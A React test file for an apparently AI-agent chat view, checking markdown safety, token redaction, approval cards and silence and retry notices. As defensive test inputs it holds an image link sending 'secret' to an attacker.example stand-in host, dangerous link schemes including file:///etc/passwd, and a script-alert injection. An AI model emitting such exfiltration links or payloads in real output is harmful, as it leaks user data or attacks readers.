import { act, fireEvent, render, screen } from '@testing-library/react'
import { afterEach, describe, expect, it, vi } from 'vitest'
import ThreadView from './ThreadView'
import { ToolStepRow } from './ToolStepList'

const show = (text: string) => render(<ThreadView entries={[{ key: 'a', kind: 'assistant', text }]} working={false} />)

describe('ThreadView markdown safety', () => {
  it('rendersAnImageAsTextWithNoImgElementAndNoRequest', () => {
    const fetchSpy = vi.spyOn(globalThis, 'fetch')
    const { container } = show('Look ![chart](https://attacker.example/?d=secret) and <img src="https://attacker.example/x">')

    expect(container.querySelector('img')).toBeNull()
    expect(screen.getByText(/\[image: chart \(https:\/\/attacker\.example\/\?d=secret\)\]/)).toBeInTheDocument()
    expect(fetchSpy).not.toHaveBeenCalled()
    fetchSpy.mockRestore()
  })

  it.each(['javascript:alert(1)', 'data:text/html;base64,AAAA', 'vbscript:x', 'file:///etc/passwd'])('doesNotMakeA%sLink', (href) => {
    const { container } = show(`[click me](${href})`)

    expect(container.querySelector('a')).toBeNull()
    expect(screen.getByText('click me')).toBeInTheDocument()
  })

  it('opensHttpsLinksInANewTabWithoutLeakingTheOpener', () => {
    show('[docs](https://example.com/a)')

    const link = screen.getByRole('link', { name: 'docs' })
    expect(link).toHaveAttribute('href', 'https://example.com/a')
    expect(link).toHaveAttribute('target', '_blank')
    expect(link).toHaveAttribute('rel', 'noopener noreferrer nofollow')
  })

  it('allowsMailtoAndKeepsRawHtmlEscaped', () => {
    const { container } = show('[mail](mailto:a@b.c) <script>alert(1)</script>')

    expect(screen.getByRole('link', { name: 'mail' })).toHaveAttribute('href', 'mailto:a@b.c')
    expect(container.querySelector('script')).toBeNull()
  })

  it('doesNotShowCopiedWhenClipboardApiIsUnavailable', async () => {
    const original = Object.getOwnPropertyDescriptor(navigator, 'clipboard')
    Object.defineProperty(navigator, 'clipboard', { value: undefined, configurable: true })

    try {
      show('Hello world')
      fireEvent.click(screen.getByRole('button', { name: 'Copy response' }))
      await Promise.resolve()

      expect(screen.queryByText('Copied')).toBeNull()
      expect(screen.getByText('Copy')).toBeInTheDocument()
    } finally {
      if (original) Object.defineProperty(navigator, 'clipboard', original)
    }
  })

  it('redactsPlanTokenInBothToolArgumentsAndOutput', () => {
    render(
      <ToolStepRow
        now={Date.now()}
        entry={{
          key: 't1',
          kind: 'tool',
          name: 'squid_plan_deploy',
          status: 'ok',
          argumentsJson: '{"token":"secret-arg-token","releaseId":2}',
          preview: '{"token":"sqp1.secret-output-token","risk":"High"}\nNext step: call squid_apply_plan',
        }}
      />,
    )

    const text = screen.getByTestId('tool-row').textContent ?? ''
    expect(text).not.toContain('secret-arg-token')
    expect(text).not.toContain('sqp1.secret-output-token')
    expect(text).toContain('[redacted]')
    expect(text).toContain('Next step: call squid_apply_plan')
  })

  it('I1: neverShowsApproveOrRejectForAFinishedApprovalEntryWithoutAnOutcome', () => {
    render(
      <ThreadView
        entries={[
          {
            key: 'approval-p-old',
            kind: 'approval',
            finished: true,
            approval: {
              planId: 'p-old',
              toolCallId: 'call-1',
              expiresAt: '2026-12-20T10:00:00Z',
              outcome: null,
              confirmation: {
                planId: 'p-old',
                risk: 'High',
                expiresAt: '2026-12-20T10:00:00Z',
                operations: [{ ref: 'op1', operationId: 'Deployment_CreateDeployment', summary: 'Deploy Web Shop 1.1.0 to Staging' }],
              },
            },
          },
        ]}
        working={false}
        approvalActions={{ busyId: null, onApprove: vi.fn(), onReject: vi.fn() }}
      />,
    )

    expect(screen.queryByTestId('approval-card')).toBeNull()
    expect(screen.queryByRole('button', { name: 'Approve' })).toBeNull()
    expect(screen.queryByRole('button', { name: 'Reject' })).toBeNull()
    expect(screen.getByTestId('approval-outcome')).toHaveTextContent('Not decided: the run was stopped')
  })
})


describe('ThreadView silence notice', () => {
  afterEach(() => { vi.useRealTimers() })

  const NOTICE = /No response from the model for/

  function renderRunning(overrides: { working?: boolean; lastActivityAt?: number | null } = {}) {
    const start = Date.now()
    const props = { entries: [], working: true, runStartedAt: start, lastActivityAt: start, ...overrides }
    const view = render(<ThreadView {...props} />)

    return { start, rerender: (next: Partial<typeof props>) => view.rerender(<ThreadView {...props} {...next} />) }
  }

  it('saysNothingBeforeSixtySecondsOfSilence', async () => {
    vi.useFakeTimers()
    renderRunning()

    await act(async () => { await vi.advanceTimersByTimeAsync(59_000) })

    expect(screen.queryByText(NOTICE)).toBeNull()
  })

  it('saysSoNextToTheElapsedTimeAfterSixtySeconds_AndKeepsCountingInMinutes', async () => {
    vi.useFakeTimers()
    renderRunning()

    await act(async () => { await vi.advanceTimersByTimeAsync(61_000) })
    expect(screen.getByTestId('silence-notice')).toHaveTextContent('No response from the model for 1 min. It may still be working; you can keep waiting or stop.')
    expect(screen.getByTestId('working-indicator')).toHaveTextContent('1m 01s')

    await act(async () => { await vi.advanceTimersByTimeAsync(120_000) })
    expect(screen.getByTestId('silence-notice')).toHaveTextContent('No response from the model for 3 min.')
  })

  it('goesAwayAsSoonAsSomethingArrives_AndComesBackAfterAnotherSixtySeconds', async () => {
    vi.useFakeTimers()
    const { rerender } = renderRunning()
    await act(async () => { await vi.advanceTimersByTimeAsync(130_000) })
    expect(screen.getByTestId('silence-notice')).toBeInTheDocument()

    rerender({ lastActivityAt: Date.now() })
    expect(screen.queryByTestId('silence-notice')).toBeNull()

    await act(async () => { await vi.advanceTimersByTimeAsync(59_000) })
    expect(screen.queryByTestId('silence-notice')).toBeNull()
    await act(async () => { await vi.advanceTimersByTimeAsync(2_000) })
    expect(screen.getByTestId('silence-notice')).toHaveTextContent('for 1 min')
  })

  it('isNotShownWhenTheRunIsNotWorking_ForExampleWhileWaitingForAnApproval', async () => {
    vi.useFakeTimers()
    renderRunning({ working: false })

    await act(async () => { await vi.advanceTimersByTimeAsync(300_000) })

    expect(screen.queryByText(NOTICE)).toBeNull()
  })

  it('isNotShownWithoutAClockStart', async () => {
    vi.useFakeTimers()
    renderRunning({ lastActivityAt: null })

    await act(async () => { await vi.advanceTimersByTimeAsync(300_000) })

    expect(screen.queryByText(NOTICE)).toBeNull()
  })
})


describe('ThreadView model retry notice', () => {
  afterEach(() => { vi.useRealTimers() })

  it('showsWhyAndCountsDownThenGoesWhenTheRetryIsCleared', async () => {
    vi.useFakeTimers()
    const at = Date.now()
    const retry = { attempt: 2, waitSeconds: 4, reason: 'server_error', at }
    const view = render(<ThreadView entries={[]} working runStartedAt={at} lastActivityAt={at} modelRetry={retry} />)

    expect(screen.getByTestId('retry-notice')).toHaveTextContent('The model is busy. Retrying in 4 s (attempt 2)')
    await act(async () => { await vi.advanceTimersByTimeAsync(2_000) })
    expect(screen.getByTestId('retry-notice')).toHaveTextContent('Retrying in 2 s')

    view.rerender(<ThreadView entries={[]} working runStartedAt={at} lastActivityAt={at} modelRetry={null} />)
    expect(screen.queryByTestId('retry-notice')).toBeNull()
  })

  it('isNotShownWhenTheRunIsNotWorking', () => {
    render(<ThreadView entries={[]} working={false} modelRetry={{ attempt: 1, waitSeconds: 1, reason: 'server_error', at: Date.now() }} />)

    expect(screen.queryByTestId('retry-notice')).toBeNull()
  })
})
